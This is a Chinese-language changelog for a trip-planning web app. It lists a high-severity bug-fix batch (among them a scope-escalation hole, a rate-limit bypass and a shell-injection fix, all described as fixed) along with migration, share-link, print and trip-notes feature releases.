高嚴重度 bug 修復批次 — 承同輪 audit 的品質掃描（見 v2.46.0），對 80 條 risky finding 中的 15 條 HIGH 做對抗式 verify（11 real / 2 partial / 1 disputed FP），逐條重讀實際程式碼 + schema/migrations 確認後修復。15 條 confirmed-real 全修，附 13 條 regression test。tsc 0 error，3217 測試全綠。

### Security
- **`PATCH /api/dev/apps/:client_id` 權限升級漏洞** — allowed_scopes 沒走 allowlist（POST 有擋、PATCH 漏），自助使用者可把自己的 app 設成 `['admin']`，再用 client_credentials 換到 admin-scoped token → 跨租戶讀寫任意行程。改 export `validateScopes` 並在 PATCH 沿用（非空守衛 + allowlist enforce）。
- **`/api/route`、`/api/poi-search`、`/api/reports` rate limit 完全失效** — 三個公開端點 `await bumpRateLimit(...)` 後丟掉回傳值（該函式回 `{ok:false}` 不 throw），lock 後仍放行 → 未登入者可無限打付費 Google Routes / Places API（billing DoS）。改捕捉結果，`!ok` 時回 429 + `Retry-After`（對齊 autocomplete）。

### Fixed
- **共編 invitation accept 在 prod 100% 失敗** — `invitation-accept.ts` INSERT 仍列 migration 0047 已 DROP 的 `email` 欄 → D1 throw → 整個 batch 失敗（簽到時靜默吞掉）。改 `INSERT ... (trip_id, role, user_id)`。
- **「移動景點到其他天」在 prod 100% 不動** — `EntryActionPage` 移動送 camelCase `dayId`，backend `ALLOWED_FIELDS` 要 snake_case `day_id`（camelCase 家族）。
- **Google search cache 當天永不過期** — `maps/cache.ts` `expires_at` 存 ISO（`T`/`.SSSZ`），與 SQLite `datetime('now')` 做字串比較時恆大 → cache 命中過期列、cleanup 也掃不掉。改存 SQLite-native `YYYY-MM-DD HH:MM:SS`。
- **所有 TS cron / api-server 的 Telegram 警報靜默不發** — `cron-shared.ts` 只讀 `TELEGRAM_BOT_TOKEN`，`.env.local` 只有 `TELEGRAM_BOT_HOME_TOKEN`。加 sibling fallback。
- **admin rollback 撞無 `updated_at` 欄的表會 SQL error** — `update` rollback 無條件加 `updated_at = CURRENT_TIMESTAMP`，但 `trip_permissions` / `poi_relations` / `trip_requests` 無此欄。改由 `TABLE_COLUMNS`（檔案自有 schema allowlist）推導，drift-proof。
- **admin `insert→delete` rollback 不檢查 DELETE 是否命中** — 補 `meta.changes === 0 → DATA_NOT_FOUND`，不再寫 phantom audit。
- **daily-report email「行程修改統計」永遠「查詢失敗」** — `daily-report.js` 查不存在的 `requests` 表，改 `trip_requests`。
- **Explore 存的 POI 沒存 `place_id`** — `findOrCreatePoi` / `batchFindOrCreatePois` INSERT + COALESCE + caller（find-or-create endpoint、ExplorePage）補 `place_id`，新 POI 可立即 enrich（不必等 30 天 backfill）。
- **行程筆記 accordion `<button>` 內嵌互動 `<button>`（invalid HTML / a11y）** — 外層改 `<div role="button" tabIndex=0>` + Enter/Space 鍵盤處理 + `:focus-visible` ring。
- **`PATCH /entries/:eid` OCC catch 吞掉 AppError 變 503** — 補 canonical `if (err instanceof AppError) throw err;`（目前 unreachable，防未來 refactor）。
- **`PUT /days/:num` RETURNING id fallback 0** — 補 phantom-id 守衛（目前 unreachable，防未來 refactor）。

#### Medium 批次（同輪 verify 的 medium tier，8 條）
- **手機底部導覽**：`GlobalBottomNav` 的「行程」tab 只在 `/trip/:id` 精確匹配 active → 所有子路由（編輯/筆記/健檢…）底部無 active tab。改用 `DesktopSidebar` 的 canonical pattern（含 `MAP_ACTIVE_PATTERNS` 補 `stop/:id/map`），手機與桌機一致。
- **`PATCH /api/dev/apps/:client_id`** 送 `{app_name: null}` 會 `null.trim()` TypeError → 改 `typeof === 'string'` 守衛。
- **分享頁 OG title** 對 destination-named 行程（`title=''`）顯示破標題 → `title || name || '行程'` fallback（對齊 `/s/[token]`）。
- **`ShareLinkModal`** 到期日 pre-fill 用 UTC → 非 UTC 時區差一天，改 local date getters。
- **`daily-check`** stuck-cutoff 把 D1 naive datetime 當 local 解析 → 補 UTC normalize。
- **`requests/[id]` AI 筆記 dedup** SELECT 漏 `ai_source` 過濾 → lodging-tips 與 tips prompt 互相污染，補 `AND ai_source = ?`。
- **`PATCH /entries/batch`** `start_time`/`end_time` 接受任意字串 → 補 `TIME_RE`（HH:MM）驗證。
- **匯入目的地上限**：import 容許 50 但 PUT 編輯上限 30 → 匯入 31-50 個目的地的行程變不可編輯。`MAX_DESTINATIONS` 對齊為 30。

#### 其餘 medium + low（同輪 verify 的剩餘 confirmed-real，~32 條）
- **安全**：`backfill-poi-addresses` 改 direct argv（拔 `sh -c` shell injection）；`dev/apps` POST 補 `homepage_url` https 驗證 + `app_description` 長度上限；`audit` 端點 `request_id` 補正整數驗證（NaN 不再進 D1）；`docs/[type]` PUT 補 body byte cap。
- **race / OCC**：`oauth/callback/google` 首次登入並發 UNIQUE race 補 recovery；`trip_segments` PATCH「缺 coords / 無 API key」分支補 `version + 1`（OCC 一致）+ 最終 SELECT null guard；`_poi` batch re-fetch 補 `SYS_DB_ERROR` guard（取代裸 TypeError）。
- **可靠性 / 韌性**：`_gcp_monitoring` 兩個 outbound fetch 補 10s AbortController timeout（admin quota endpoint 不再可能無限 stall）；`poi-favorites` add-to-trip sort_order 用 null append sentinel（gapped sequence 不再漏 shift）；`days/:num/entries` POST 回正確 `entry_pois_version` + 驗 `sort_order`。
- **時區 / 顯示**：`FlightsSection` date-only 解析改 noon-anchor（非 UTC 時區不再差一天）；`poiHours` 24h 週排程格式 + 休息日 condense；`AlertPanel` is-warning 改 design token（dark mode 終於自適應；light mode 顏色微調）。
- **正確性 / 清理**：`reports` dedup 用 normalize 後的 url；`shares` / `shares/[shareId]` 補 RETURNING null guard；`recompute-travel` 把 `Date.now()` hoist 出迴圈；`notes/_shared` 重複 id 回 400（非 403）；`validate-redirect-uris` 認 IPv6 `::1` localhost；`normalize-address` 拔不可達 regex；`ConsentPage` 補 useEffect 依賴；`MapLinks` 補 `tp-map-link-inline` class；`cron-shared` 拆 Telegram 兩種失敗的 warn flag；`google-poi-initial-backfill` `EnrichResult` 型別對齊 camelCase。
- _跳過_：`AlertPanel` 之外 2 條純 dead-code（`DaySection` 未用 prop、`maps/region` dead export + 其 test）revert 不做（cascade churn > 價值）；`docs/[type]` D1 batch>100 判 false-positive 不改。

#### partial hardening（17 條 real-but-unreachable，做掉 13）
防未來 refactor 的 1-行硬化：`TimelineRail` drag fallback id 用 positional index（null-id entry 不再碰撞）；`notes/_shared` 非 OCC UPDATE row 消失補 404；`days/:num` PUT 回 DB read-back 的 `dayVersion`（非本地猜值）；`oauth/userinfo` `created_at` 補 `Z`；`account/sessions` 改用 canonical `parseUtcDate`；`account/connected-apps` + `dev/apps` GET 的 `JSON.parse` 加 guard（壞 row degrade 不 500）；`invitations/accept` 補 `waitUntil`；`backfill-health-check-replies` 補 `TRIPID_RE` guard（shell injection）；`google-quota-monitor` fatal handler await alert；`trips` `nullableInt`→`nullableNum`（float 欄正名）；`ChatPage` `send` 補 `user` 依賴；`hkdf` cache key 用全 secret。_跳過 4 條_：`routes.ts` dead export（suggestion wrong-headed）、`PoiFavoritesPage` page-clamp（naive 修法會把使用者拉回第 1 頁）、`migrate-entries-to-pois`（已執行的一次性 script）、`invitation-token`（純 refactor）。

## [2.43.1] - 2026-06-02

### Fixed
- **行程檢視顯示錯誤行程（私人 clone 導航 bug）** — 從行程列表點選自己的「私人複製行程」（`data_source='cloned'`、published=0）時，行程檢視（`/trips?selected=` sheet 或直接 `/trip/:id`）TitleBar 顯示正確標題，timeline 卻渲染「第一個 published 行程」的內容（標題對、行程錯）。根因：`TripPage` 解析要渲染哪個 trip 時用 permission-filtered `/api/trips`（排除使用者自己的私人 clone）比對，比對不到就 silently fallback 到 defaultTrip。修正：抽出純函式 `resolveTripId` — 明確導航目標（URL / `?selected=` / 舊 `?trip=`）即使不在 `/api/trips` 也信任它，存取權由 `useTrip` 的實際 fetch 驗證（403/404 → error state，絕不 silently 顯示另一個 trip）。QA 2026-06-02 prod 實測抓到。純前端邏輯修正，無 migration / 無 schema 變更。

## [2.43.0] - 2026-06-02

### Changed
- **備註改 per-POI（取代 entry-level 整體備註）** — 一個停留點可有 1 正選 + N 備選 POI，現在**每個正選/備選景點各自一條備註**（`trip_entry_pois.note`），取代原本整個停留點共用一條的 `trip_entries.note`。編輯景點頁（EditEntryPage）採已簽核 Variant B「點擊編輯備註行」：master 卡 + 每個 alternate row 各有可就地展開的備註欄（autosave、空 → 「+ 加備註」），底部整體備註 section 移除。行程每天景點（TimelineRail）顯示**正選的備註**，inline 快速編輯 repoint 到正選 POI（無 master 時停用編輯）。

### Added
- **新端點 `PATCH /api/trips/:id/entries/:eid/pois/:poiId`** — per-POI 備註 UPDATE，body `{ note }`（trim 後空字串 → 清除；上限 1000 字；亂碼偵測；LWW，刻意不 bump `entry_pois_version` 以免誤殺 swap OCC token）。權限 `requireAuth` + `hasWritePermission` + `verifyEntryBelongsToTrip` + 驗證 poi 確屬該 entry。

### Migration
- **0078**（方案 B，單一 PR 直接 DROP）：backfill 既有 `trip_entries.note` 併進對應 entry 的 master `trip_entry_pois.note`（master 空 → 用 entry note；皆非空 → 換行串接，避免資料遺失），再 `DROP COLUMN trip_entries.note`。6 個 entry 建立路徑（PUT /days、POST /entries、copy、share clone、import、poi-favorites add-to-trip）+ `PATCH/GET /entries` + `mapDay` + export/import + `rollback.ts` 白名單 + `daily-check.js` hygiene 全數 cutover。
- **⚠️ Deploy 順序硬規則（不可顛倒）**：`merge → backend deploy（已 cutover）→ apply migration 0078`。先 DROP 會讓 in-flight 舊 backend「no such column: note」fail。

## [2.42.1] - 2026-05-31

### Fixed
- **分享連結預覽卡修正（PR-B prod 補丁）** — v2.42.0 的 OG Function 從沒被執行：`public/_routes.json` 的 `include` 只列 `/api/*` + `/trip/*`，CF Pages 把 `/s/:token` 當靜態 SPA fallback 直接吐 `index.html`，連結預覽永遠是通用標題。加 `/s/*` 進 include → Function 才會跑、注入該行程的 og:title。Prod 驗證（curl `/s/:token` 看 og:title 帶行程名）才抓到——source-grep 測試過了但功能是死的。補一條防回歸測試鎖 `_routes.json` include 含 `/s/*`。

## [2.42.0] - 2026-05-31

### Added
- **分享連結預覽卡（PR-B / B1）** — 把 `/s/:token` 貼到 LINE/Messenger/Slack 等，連結預覽現在顯示**該行程**的名稱 + 日期 + 目的地（不再是通用標題）。新 Pages Function `functions/s/[token].ts` 鏡射 `functions/trip/[[path]].ts`：取 SPA shell 用 HTMLRewriter 注入 og/twitter meta。只查永遠公開的欄位（不碰 owner PII / 筆記）；token 無效/已關閉/已過期或任何錯誤 → 回原始 shell（由 React 顯示「連結已失效」），永不讓頁面壞掉。

### Security / Hardening (PR-C)
- **clone 加 per-IP pre-gate**（C2）：複製端點除了 per-user（10/hr）再加 per-IP（30/hr），擋單一 IP 換帳號放大 D1 subrequest。
- **過期分享連結每日清理**（C1）：新 cron workflow `share-cleanup.yml` 每日刪除過 `expires_at + 30 天 grace` 的 `trip_shares`（token hash 不無限長）。
- **孤兒複製行程清理**（C3）：同 cron 清掉 `data_source='cloned'` 且無 owner permission 的孤兒行程（失敗 clone rollback 殘留），`NOT EXISTS` + 1 天 grace，FK cascade 清子表。
- **分享卡片建立日期改 parseUtcDate**（C4）：卡片「建立於 M/D」改用 `parseUtcDate` 解 D1 naive UTC 再顯本地日，避免近午夜 off-by-TZ。

## [2.41.0] - 2026-05-31

### Added
- **分享面板 nice-to-haves（PR-A）** — 分享管理面板升級：
  - **連結命名**（A1）：建立時可給連結取名（給爸媽 / 旅伴），卡片顯示名稱。
  - **編輯連結**（A2）：使用中連結可「編輯」改公開區塊 / 期限 / 名稱 / 匿名 **而不必換網址**（同一連結即時生效；後端 PATCH `update`，僅作用於 active 連結，revoked/expired → 404）。
  - **自訂到期日**（A3）：期限除了 永久/24時/7天/30天，新增「自訂」用 `TripDatePicker` 選日期。
  - **已關閉連結區**（A4）：關閉的連結移到可收合的「已關閉的連結」區，保留瀏覽統計，可查看或刪除。
  - **QR code + 原生分享**（B2）：新連結 banner 可顯示 QR（**本機產生**，token 不送任何第三方）+ 手機系統分享單（`navigator.share`）。

## [2.40.0] - 2026-05-31

### Added
- **分享平台完整管理面板（PR2）** — 分享 modal 升級為完整面板：建立連結時可用 pills **逐區塊開關**要公開哪些筆記（航班/住宿/預訂/行前須知/緊急聯絡，安全預設關預訂+緊急）、選**有效期限**（永久/24時/7天/30天）、勾**匿名分享**（不顯示擁有者名字）。使用中的連結以卡片列出**瀏覽數**、區塊 chips、匿名/已過期 badge，可**重新產生**（換新網址、舊的立即失效）、**關閉**、**刪除**。新增 migration 0077（`trip_shares.anonymous`）+ PATCH rotate/revoke endpoint。Mockup：`docs/design-sessions/2026-05-30-share-manage-panel.html`。
- **訪客一鍵複製到我的行程（PR3）** — 公開分享頁的「複製到我的行程」現在會把行程**複製進你的帳號**（登入後一鍵；未登入先導去登入）。只複製該連結**可見的內容**（行程本體 + 已公開的筆記區塊；未公開的緊急聯絡/預訂等**不會**被複製），複製出的行程歸你所有（`data_source='cloned'`、私人）。後端抽出共用 `functions/api/trips/_tripWrite.ts`（`resolvePoi` find-or-create / chunked batch / connect-root rollback / trips cap），import 與 clone 共用零 drift；clone 加 per-user rate-limit（10/hr）。

### Security
- clone 走 default-deny：只複製 `parseVisibleSections` 允許的筆記區塊，私人區塊永不進入複本（integration test 鎖：emergency 預設關 → 複本 0 筆）。匿名連結公開 payload `sharedBy` 強制為空，仍不洩漏 owner email/user_id。share token rotate 換 hash、舊 URL 立即 404。clone endpoint 需 auth（middleware 只 bypass GET /api/share/*）。

## [2.39.1] - 2026-05-30

### Added
- **分享連結入口進主功能區** — 「分享連結」現在出現在行程一覽卡片的 ⋯ 選單（`TripCardMenu`）與行程頁右上角的 ⋯ 選單（`EmbeddedActionMenu`），點開即建立/管理公開分享連結（`ShareLinkModal`），不必先進列印頁。

### Fixed
- **桌機分享頁 hero 太寬** — 公開分享頁 `/s/:token` 的 terracotta hero 與操作列原本在桌機全寬延展，與置中的 794px 文件不對齊。改為 hero / 操作列 / 文件同寬置中（手機仍全寬），桌機再加圓角上緣 + 上邊距讀作一張完整卡片。

## [2.39.0] - 2026-05-30

### Added
- **無登入分享行程頁（PR1：公開檢視核心）** — 新增可分享的公開連結：行程擁有者（與共編者）在列印頁按「分享連結」建立一個**不可猜的**公開網址 `/s/:token`，對方**不用登入**就能用唯讀的列印文件版面看行程，並可列印／存 PDF。版面為簽核的「分享封面」（terracotta hero「由 X 分享給你」+ 操作列）。預設公開行程、航班、住宿、行前須知；**緊急聯絡與預訂預設不公開**。連結可隨時「關閉分享」立即失效。
  - 安全（公開無登入端點）：token 用 CSPRNG（≥192-bit），DB 只存 SHA-256 hash（外洩不洩 token）；區塊過濾 **default-deny**（關閉的筆記區塊根本不查表，非前端隱藏）；找不到／已關閉／已過期一律回相同 404（無 enumeration oracle）；公開 payload 不含 owner email/user_id（只露 display_name）；per-IP rate-limit + `no-store`/`no-referrer`/`frame-DENY` headers；管理端點 IDOR 防護（每筆操作綁 `AND trip_id`）+ 每次 re-check 即時寫入權限。
  - 重用：公開檢視重用 v2.36 `TripPrintDocument`（新增 `hideHeader`）+ 抽出共用 mapper `mapRawToPrintData`（含 `toTimelineEntry`，不在 server 重寫）；server 端 days 與授權檢視共用抽出的 `buildAllDays`（零 drift）。
  - 後續：PR2 完整管理面板（多連結／逐區塊開關／期限／瀏覽數／重新產生）、PR3 訪客一鍵複製到自己帳號。

## [2.38.7] - 2026-05-30

### Fixed
- **D1 migration 部署 workflow 修復** — 自 2026-05-25 起每次 push 到 master 的「Deploy — D1 migrations」workflow 都失敗（Telegram 一直報錯）。Root cause：v2.33.89（#778）把 prod D1 binding 移到 `[[env.production.d1_databases]]` 修 prod 登入時，漏改 migration 指令 → `wrangler d1 migrations apply trip-planner-db --remote` 缺 `--env production` 找不到 binding。修法是補上 `--env production`。同時對帳 prod `d1_migrations` 追蹤表：0072–0075 的 schema 早已手動套用但未登記，補登記避免修好後 workflow 把這 4 個當 pending 重跑（0074 非冪等，會損毀 `trip_lodgings`）。

## [2.38.6] - 2026-05-30

### Changed
- **列印頁行程筆記章節化** — 5 個區塊（航班/住宿/預訂/行前須知/緊急聯絡）改成單欄「章節」呈現：每章節有明顯標題、數量（如「5 項」）與分隔線，章節內每一筆之間用細線分隔、標題加粗。長長的行前須知不再擠成一片，一眼看得出層次。

## [2.38.5] - 2026-05-30

### Fixed
- **列印頁手機細節**（深色模式截圖回報）：① 右上「關閉」按鈕在深色模式下看不見 → 列印預覽改用固定淺色（列印本來就是白紙），按鈕恢復清楚。② 景點的備選/備註/交通內文改成全寬靠左一欄，不再縮在時間欄下擠成一小塊。③ 行程筆記每筆分成「標題」與「內文」，行前須知那種「- 」清單會逐行斷落，不再黏成一大段。

## [2.38.4] - 2026-05-30

### Fixed
- **列印頁手機時間欄** — 有起訖時間的景點（如 12:00-13:30）在手機堆疊版面時，時間會疊到標題上。加寬時間欄到容得下完整時間範圍，桌機/列印同步調整。

## [2.38.3] - 2026-05-30

### Fixed
- **列印頁手機版面** — 列印文件的緊湊表格在手機上 3 欄硬擠、字太小。改成 responsive：手機自動把每個景點直式堆疊（時間+標題一行、備選/備註/交通在下方），桌機與實際列印/PDF（A4）維持原本表格版面。用 container query 依「文件本身寬度」切換，所以手機產生的 PDF 仍是正確的 A4 表格。

## [2.38.2] - 2026-05-30

### Changed
- docs：CLAUDE.md naming history 補上行程列印/匯出/匯入 redesign（v2.36.0–2.38.1）里程碑記錄（開發文件，無功能變更）。

## [2.38.1] - 2026-05-30

### Fixed
- **匯入行程**：含景點的行程匯入失敗（prod 驗證發現）。景點資料表對「名稱 + 類型」有唯一索引，匯入時若該景點已存在就會撞索引整筆失敗。改為「找不到才新建、找到就沿用既有景點」（永不改動既有景點資料），並去除同一站重複指向同一景點的情形。

## [2.38.0] - 2026-05-30

### Added
- **匯入行程 JSON** — 行程列表右上「匯入」按鈕，選一個之前匯出的 JSON 檔，就能把整趟行程（每天景點、交通、住宿、行程筆記）原封不動建成一個新行程。匯入永遠建立新行程，不會覆蓋既有資料。

## [2.37.0] - 2026-05-30

### Changed
- **PDF 匯出改用列印文件** — 下載 PDF 現在輸出跟列印頁一樣的「全展開」文件（每天景點、交通、住宿、行程筆記一次到齊），不再因畫面收合而漏掉內容。
- **JSON 匯出改為可重新匯入的格式** — JSON 檔現在包含完整行程 + 行程筆記 + 站間交通，之後可以整趟匯回（為即將推出的「匯入」功能鋪路）。

### Removed
- **移除 CSV 與 Markdown 下載** — 兩種格式已不再使用。下載格式只保留 PDF 與 JSON。

## [2.36.0] - 2026-05-30

### Added
- **行程列印文件**（`/trip/:id/print`）— 全新的列印頁，把整趟行程攤成「一頁式、全展開」的文字文件：每天的景點、★評分、備選地點、站與站之間的交通、住宿，加上行程筆記 5 區塊（航班／住宿／預訂／行前須知／緊急聯絡）一次印齊。文字優先、少量圖示，適合直接列印帶著走。
- 列印選單（行程 ⋯ → 列印）現在打開這個新文件頁；按「列印」即喚起瀏覽器列印。

### Changed
- 列印不再沿用互動畫面的收合狀態 — 改成從行程資料直接產生文件，所以收合中的內容也一定會完整印出（解決舊版列印「收合的東西印不出來」）。
- 列印文件多頁排版（每日區塊不跨頁切斷），純黑白文字版面。
- 0 天行程顯示「尚無行程」、空的筆記區塊自動省略。

## [2.35.1] - 2026-05-30

### Changed
- docs：CLAUDE.md naming history 補上行程筆記 2.34.47–2.35.0 里程碑記錄（開發文件，無功能變更）。

## [2.35.0] - 2026-05-30

**🎉 Milestone — 行程筆記（Trip Notes）功能完成**

把跨工具的旅遊雜訊集中在一頁。每趟行程現在有一個獨立的「行程筆記」頁（`/trip/:id/notes`，從行程卡片 ⋯ 或聊天進入），用 5 個 section 收納行前要記的所有東西：

- **航班** — 航空/航班/出發抵達機場 + 起飛抵達時間
- **住宿** — 飯店/地址/入住退房/訂房編號/電話
- **預訂** — 餐廳/活動/票券…類型 + 時間 + 預訂編號
- **行前須知** — 貨幣/通訊/簽證…自由筆記（支援 markdown）
- **緊急聯絡** — 駐外館處/警消/保險…聯絡人，電話可直接撥

**AI 可代寫**「行前須知」與「緊急聯絡」（依目的地自動生成）。每個 section 支援新增 / 編輯 / 刪除 / 拖曳排序，編輯即時 autosave，欄位全用網站規範的客製化日期/時間/下拉選擇器（無原生瀏覽器 chrome），手機桌機一致。

此版號標記 2.34.0–2.34.50 累積的行程筆記開發（PR1–PR50：5-table schema、CRUD UI、AI 生成、canonical input 對齊、編輯 UX、prod QA 修正）正式收斂為 2.35.0 minor release。沒有新程式碼變更，純里程碑版號。

## [2.34.50] - 2026-05-30

**Fix — 行程筆記編輯加「關閉」button + 修手機左右滑動（prod QA follow-up）**

兩個 prod QA 回報：(1) 編輯一筆筆記（航班/住宿/預訂/行前須知/緊急聯絡）時只有「刪除」，沒有不刪除就退出編輯的方法；(2) 行程筆記頁在手機可以左右滑動（水平捲動）。

- **加「關閉」button**：5 個 section 的編輯表單底部，刪除左側新增 ghost 樣式「關閉」button，點了收合回顯示模式（不刪資料，改動已 autosave）。
- **修手機左右滑動**：`.tp-notes-shell` 是 CSS grid 但沒定義 column，隱式 `auto` column 撐到內容 max-content → page body 比視窗寬 → 手機可左右滑。加 `grid-template-columns: minmax(0, 1fr)` 把 column 上限鎖在視窗寬度。

### Added
- 行程筆記 5 section 編輯表單「關閉」button（ghost，收合編輯）。

### Fixed
- 行程筆記頁手機水平捲動（`.tp-notes-shell` grid column blowout）。

## [2.34.49] - 2026-05-30

**Fix — 行程筆記 NoteDateTimeField 時間選擇器爆高（v2.34.48 prod QA follow-up）**

v2.34.48 把原生 date/time 換成 `NoteDateTimeField`（date + time picker）後，時間選擇器被擠在 92px 窄欄，22px 粗體的「--:--」placeholder 在連字號處斷行 → 觸發器爆到 125px 高，跟旁邊 44px 的日期選擇器高度不齊。修正：時間欄寬度 92px → 128px（容得下單行「--:--」+ chevron）、加 `white-space: nowrap`、欄位上限 460px（日期不再被撐到全寬留白）。日期與時間選擇器現在等高並排。

### Fixed
- `NoteDateTimeField` 時間選擇器高度爆增 / 與日期選擇器不齊（prod QA round 1）。1 條 regression test 鎖 `white-space: nowrap`。

## [2.34.48] - 2026-05-30

**Fix — 行程筆記編輯表單對齊 canonical input 系統（QA：高度不一致 + 原生 date/time）**

行程筆記 5 個 section 的編輯表單原本用原生 `<input>` / `<select>` / `<input type="datetime-local">` + 各自散落的 ad-hoc CSS（沒設 min-height），導致原生日期/時間欄位比文字欄位高、同一列高度不齊，且出現原生瀏覽器 date/time 介面，未遵守設計規範。改為全站 canonical 系統：文字/textarea → `.tp-input-long`（44px）、原生 `<select>` → `TripSelect`、原生 `datetime-local` → 新 `NoteDateTimeField`（terracotta `TripDatePicker` + `TripTimePicker` popover）。所有編輯欄位高度一致、無原生 chrome。

### Changed
- 行程筆記 FlightsSection / LodgingsSection / ReservationsSection / PretripSection / EmergencySection 編輯表單改用 canonical input 元件（`.tp-input-long` / `TripSelect` / `NoteDateTimeField`），移除各 section 散落的 ad-hoc edit-grid input CSS。

### Added
- `NoteDateTimeField` — 組合 `TripDatePicker` + `TripTimePicker` 取代原生 `datetime-local`，I/O 維持 datetime 字串（含 split/combine helper）。11 條 regression test 鎖定（無原生 date/time/select、canonical 元件接線、datetime helper round-trip）。

## [2.34.47] - 2026-05-30

**Fix — 行程筆記頁標題對沒有自訂名稱的行程顯示行程名（QA F1）**

用目的地命名的行程（如「東京都、青森縣」、「台南」，沒有自訂 title）在行程筆記頁，標題列原本只顯「行程筆記」、空狀態 hero 的行程名也空白，看不出在哪一趟。現在對齊行程卡片與其他頁面的 canonical `title || name` 顯示名 pattern：標題列顯「行程筆記 — 東京都、青森縣」、hero 也帶行程名。有自訂標題的行程不受影響。

### Fixed
- 行程筆記頁 TitleBar 與空狀態 hero eyebrow 對 `title` 為空字串的行程改用 `title || name` fallback（之前用 `?? null` 接不到空字串 → 缺行程識別）。prod QA v2.34.46 發現，4 條 regression test 鎖定（空字串 / 自訂標題 / 純空白 / 兩者皆空）。

## [2.34.46] - 2026-05-29

**Revert + Drop — PR46：移除旅館 Day 關聯（整套）+ 還原 autosave-on-blur + edit mode 只剩刪除 button**

User feedback：「保留 autosave 按鈕只保留刪除, 程式也要修改, 還有 移除旅館的關聯DAY 包含 table 都移除」。Reverse PR44 + follow-up 改動：

1. **Migration 0075 DROP `trip_lodging_days` table + index** — 旅館不再關聯 day（純資訊頁面用途，不影響 timeline）
2. Backend `_shared.ts` + `notes.ts` aggregator — 拔 junction batch fetch / `replaceLodgingDayIds` / `loadLodgingDayIds` / `extractDayIds` 函式 + audit `day_ids` payload + response echo
3. `LodgingsSection.tsx`：拔 `dayIds: number[]` field、`TripContext.days` import、`useNavigate`、`handleNavigateDay`、multi-checkbox UI、read mode day chips、相關 CSS（`tp-notes-lodging-day-checkboxes` / `tp-notes-lodging-day-chk` / `tp-notes-lodging-day-empty`）
4. **還原 autosave-on-blur** — 5 sections（Lodgings/Flights/Reservations/Pretrip/Emergency）拔 `pendingRef` stage+flush 模式 + `handleCompleteEdit`，改回 v2.33.108 blur 即單 field PATCH with `expectedVersion` OCC
5. **拔「完成」button** — edit-actions 只剩刪除 button（`tp-btn-destructive`），移除 `tp-btn-primary 完成`、`onCloseEdit` prop、`*-close-edit-N` testid
6. `TripNotesPage` `TripLodging` interface 拔 `dayIds`

Test 改動：
- 砍 `notes-aggregator-lodging-day-ids.test.ts`（PR45 junction regression test 不再適用）
- 改 `migration-0073-trip-notes.test.ts` 既有「junction CASCADE」test → 「junction table 已 DROP + lodging row 獨立」test
- 改 `notes-sections-coverage.test.tsx` Reservations「Edit blur stage only，完成 click → batch PATCH」→「blur → autosave PATCH 直接觸發」+ 新「完成 button 已移除」test
- 改 `flights-section.test.tsx` 2 條 stage+flush test → 對應 autosave-on-blur test + 新「完成 button 已移除」test
- 改 `trip-notes-edit-actions-text-buttons.test.ts` 「JSX 用 tp-btn-primary 完成」test → 「完成 button 已移除」regression test
- 拔 mock data `dayIds: []` from `trip-notes-page.test.tsx` + e2e `trip-notes.spec.js` fixture
- 新 `migration-0075-drop-lodging-day-junction.test.ts`（4 條 regression：table 不存在 / index 不存在 / trip_lodgings 仍存在 / SQL 只 DROP）

## [2.34.45] - 2026-05-29

**Fix — PR45：trip-notes aggregator endpoint 漏 lodging.day_ids（PR44 prod regression hotfix）**

PR44 把 `trip_lodgings.day_id INT` 改 `trip_lodging_days` junction table 後，prod trip-notes 頁面 crash「Cannot read properties of undefined (reading 'map')」。

Root cause：PR44 把 junction batch fetch 加在 `_shared.ts::listNotesSection`（individual section endpoints 走得到），但主入口 `functions/api/trips/[id]/notes.ts` aggregator 走自己的 5×raw SELECT，不經 `listNotesSection` → `lodgings[].dayIds` 永遠 `undefined` → frontend `LodgingsSection.tsx` 對 dayIds `.includes(d.id)` / `.map(...)` 全 crash。

Fix：`notes.ts` aggregator 加同樣 junction batch query — `SELECT lodging_id, day_id FROM trip_lodging_days WHERE lodging_id IN (...)`，map 進 `lodgingsWithDayIds`，response `lodgings` 改回 `lodgingsWithDayIds`。

4 條 source-grep regression test 鎖 aggregator 路徑：
1. `FROM trip_lodging_days WHERE lodging_id IN` 存在
2. `day_ids: byLodgingId.get` 賦值
3. `?? []` 空 array fallback
4. response 用 `lodgings: lodgingsWithDayIds`

## [2.34.44] - 2026-05-29

**Feat + Fix — PR44：trip-notes UI polish + 住宿多天 schema 正規化（user 多 feedback 一次處理）**

User 截圖 prod 後反饋 4 個問題 + 1 個新需求，全 1 commit 處理：

### Changed

1. **拔讀模式 edit pencil button**（5 section）— row body click 已可進編輯，pencil ✏ 多餘 → 拔。
2. **Trash icon ghost 風格對齊**（5 section）— `.is-danger:hover` 拔 background fill，只 opacity 0.7→1 + 文字色變化，對齊 `.tp-btn-ghost` 慣例。Icon 16×16（原 14px）。
3. **編輯 input value 顯示** — 5 section edit-grid input/textarea 補 `color: var(--color-foreground)` rule，修「飯店名稱沒帶出來」低 contrast bug。
4. **住宿連結 Day 多選 + schema 正規化**（user 指示「不要 JSON，要 table 正規化設計」）：
   - Migration **0074_trip_lodging_days_junction.sql**：
     - 新 `trip_lodging_days` junction table (lodging_id, day_id) 複合 PK
     - `ON DELETE CASCADE` 雙向（刪 lodging 或 day → junction 自清）
     - Backfill：原 `trip_lodgings.day_id NOT NULL` 寫進 junction
     - 拔 `trip_lodgings.day_id` column（NEW TABLE pattern）
   - Backend `functions/api/trips/[id]/notes/_shared.ts`：
     - `ALLOWED_FIELDS['trip_lodgings']` 拔 `day_id`
     - 新 helper `replaceLodgingDayIds()` + `loadLodgingDayIds()` + `extractDayIds()`
     - `listNotesSection`：lodgings batch 補 `day_ids` 陣列
     - `createNotesRow` + `updateNotesRow`：handle body.day_ids → INSERT/replace junction
     - PATCH 容許只更新 day_ids（bump version 即使無其他欄位）
   - Frontend `LodgingsSection.tsx`：
     - `TripLodging.dayId: number | null` → `dayIds: number[]`
     - 讀模式 multiple chip 顯每個 day
     - 編輯模式 single `<select>` → multi-checkbox chip UI（label 註明「可多選 — 不連續天請拆多筆」）
   - User feedback「不連續天的相同飯店視為不同紀錄」→ UI 提示由 user 拆 row（系統不自動拆，給 user 控制權）

### Why

User 直接 prod 截圖反饋：(a) UI 多餘 icon (✏)（b) icon 風格不一致（c) 編輯值顯示異常（d) 跨天住宿無法表達 multi-day。一次 1 commit 全處理，schema 改動走正規化（無 JSON column）。

### Tests

- `tests/unit/migration-0073-trip-notes.test.ts` 既有 `trip_lodgings.day_id SET NULL` test 改成「v2.34.44 migration 0074: junction CASCADE — 刪 day junction 清，lodging 保留」
- `tests/unit/notes-sections-coverage.test.tsx` mock data `dayId: null` → `dayIds: []`
- `tests/unit/trip-notes-page.test.tsx` 同上 mock 更新
